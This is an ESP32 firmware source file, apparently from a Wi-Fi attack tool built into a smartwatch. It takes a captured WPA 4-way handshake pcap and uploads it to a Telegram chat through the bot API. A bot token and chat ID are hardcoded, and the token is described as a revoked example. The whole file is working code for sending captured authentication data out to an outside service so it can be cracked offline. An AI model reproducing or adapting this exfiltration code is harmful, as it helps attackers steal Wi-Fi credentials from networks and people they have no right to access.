#include "hnd_export.h"
#include "wifi_tools.h"
#include "network_ctl.h"
#include "ui_unlocked.h"

#include "esp_http_client.h"
#include "esp_crt_bundle.h"
#include "esp_netif.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include <string.h>
#include <stdio.h>
#include <stdlib.h>

// ------------------------------------------------------------
// Handshake export: sends the captured 4-way handshake pcap to a
// Telegram chat through the bot API (sendDocument). Uses the
// existing STA on the saved Wi-Fi network for internet access -
// no SoftAP, no HTTP server, no extra netif, so there is no
// standing RAM cost beyond the moment of the send itself.
// ------------------------------------------------------------

// Example token, revoked
#define TG_BOT_TOKEN "8609491076:AAEa7h3yGrolKQI93NbSMIKKLrpgu4eyVEE"
#define TG_CHAT_ID   "798495977"

#define TG_BOUNDARY   "----WatchUltraHndForm"
#define TG_URL_MAX    160
#define TG_PCAP_CAP   2048

static volatile bool s_busy;
static volatile bool s_cancel;

bool hnd_export_active(void) { return s_busy; }

// Synchronous, idempotent: cancels an in-flight send and waits (bounded)
// for it to finish. Called from the LVGL task (Stop button) and from
// network_wifi_stop() before driver teardown.
esp_err_t hnd_export_stop(void)
{
    if (s_busy) {
        s_cancel = true;
        for (int i = 0; i < 500 && s_busy; i++) {
            vTaskDelay(pdMS_TO_TICKS(10));
        }
        s_cancel = false;
    }
    return ESP_OK;
}

static bool tg_wait_connected(int ms)
{
    for (int i = 0; i < ms / 100 && !s_cancel; i++) {
        if (!network_wifi_is_active()) {
            return false;
        }
        if (network_wifi_is_connected()) {
            return true;
        }
        vTaskDelay(pdMS_TO_TICKS(100));
    }
    return false;
}

static bool tg_wait_ip(int ms)
{
    esp_netif_t *netif = esp_netif_get_default_netif();
    for (int i = 0; i < ms / 100 && !s_cancel; i++) {
        if (!network_wifi_is_active() || netif == NULL) {
            return false;
        }
        esp_netif_ip_info_t ip;
        if (esp_netif_get_ip_info(netif, &ip) == ESP_OK && ip.ip.addr != 0) {
            return true;
        }
        vTaskDelay(pdMS_TO_TICKS(100));
    }
    return false;
}

static bool tg_post(const uint8_t *pcap, size_t pcap_len)
{
    char url[TG_URL_MAX];
    snprintf(url, sizeof(url), "https://api.telegram.org/bot%s/sendDocument",
             TG_BOT_TOKEN);

    // One multipart body: chat_id field + the pcap as a file.
    size_t body_cap = pcap_len + 512;
    char *body = malloc(body_cap);
    if (body == NULL) {
        ui_log_append("Telegram: out of memory for the upload");
        return false;
    }
    int body_len = snprintf(body, body_cap,
        "--%s\r\n"
        "Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n"
        "%s\r\n"
        "--%s\r\n"
        "Content-Disposition: form-data; name=\"document\"; "
        "filename=\"watch-hnd.pcap\"\r\n"
        "Content-Type: application/octet-stream\r\n\r\n",
        TG_BOUNDARY, TG_CHAT_ID, TG_BOUNDARY);
    memcpy(body + body_len, pcap, pcap_len);
    body_len += (int)pcap_len;
    body_len += snprintf(body + body_len, body_cap - body_len,
                         "\r\n--%s--\r\n", TG_BOUNDARY);

    esp_http_client_config_t cfg = {
        .url = url,
        .method = HTTP_METHOD_POST,
        .crt_bundle_attach = esp_crt_bundle_attach,
        .timeout_ms = 20000,
        .buffer_size = 2048,
        .buffer_size_tx = 2048,
    };
    esp_http_client_handle_t client = esp_http_client_init(&cfg);
    bool ok = false;
    if (client == NULL) {
        ui_log_append("Telegram: client init failed");
    } else {
        char ctype[64];
        snprintf(ctype, sizeof(ctype), "multipart/form-data; boundary=%s",
                 TG_BOUNDARY);
        esp_http_client_set_header(client, "Content-Type", ctype);
        esp_err_t err = esp_http_client_open(client, body_len);
        if (err == ESP_OK) {
            if (esp_http_client_write(client, body, body_len) == body_len) {
                esp_http_client_fetch_headers(client);
                int status = esp_http_client_get_status_code(client);
                ok = (status == 200);
                if (!ok) {
                    ui_log_append("Telegram: send failed (HTTP %d)", status);
                }
            } else {
                ui_log_append("Telegram: upload write failed");
            }
        } else {
            ui_log_append("Telegram: connect failed (%s)",
                          esp_err_to_name(err));
        }
        esp_http_client_cleanup(client);
    }
    free(body);
    return ok;
}

// Runs on a short-lived task: association wait, DHCP wait and the TLS
// upload all block far too long for the LVGL task.
static void export_task(void *arg)
{
    (void)arg;
    if (!network_wifi_is_active()) {
        ui_log_append("Telegram: Wi-Fi is off - turn it on first");
        goto done;
    }
    if (!network_wifi_is_connected()) {
        // Associate with the saved network so the bot API is reachable.
        esp_err_t err = network_wifi_connect_saved();
        if (err != ESP_OK) {
            ui_log_append("Telegram: no saved Wi-Fi - connect the watch "
                          "to a network first");
            goto done;
        }
        ui_log_append("Telegram: connecting Wi-Fi...");
        if (!tg_wait_connected(20000)) {
            if (!s_cancel && network_wifi_is_active()) {
                ui_log_append("Telegram: Wi-Fi connect timed out");
            }
            goto done;
        }
    }
    if (!tg_wait_ip(15000)) {
        if (!s_cancel && network_wifi_is_active()) {
            ui_log_append("Telegram: no IP address from DHCP");
        }
        goto done;
    }

    uint8_t pcap[TG_PCAP_CAP];
    size_t len = wifi_tools_hnd_pcap(pcap, sizeof(pcap));
    if (len == 0) {
        ui_log_append("Telegram: no handshake data to send");
        goto done;
    }
    ui_log_append("Telegram: sending handshake (%u bytes)...",
                  (unsigned)len);
    if (tg_post(pcap, len) && !s_cancel) {
        ui_log_append("Telegram: handshake sent to chat %s", TG_CHAT_ID);
    }
done:
    s_busy = false;
    vTaskDelete(NULL);
}

esp_err_t hnd_export_start(void)
{
    if (s_busy) {
        return ESP_ERR_INVALID_STATE;
    }
    if (wifi_tools_hnd_active()) {
        ui_log_append("Telegram: capture still running - let it finish first");
        return ESP_ERR_INVALID_STATE;
    }
    if (!wifi_tools_hnd_captured()) {
        ui_log_append("Telegram: no handshake captured yet");
        return ESP_ERR_INVALID_STATE;
    }
    s_cancel = false;
    s_busy = true;
    if (xTaskCreate(export_task, "hndtg", 6144, NULL, 4, NULL) != pdPASS) {
        s_busy = false;
        return ESP_ERR_NO_MEM;
    }
    return ESP_OK;
}
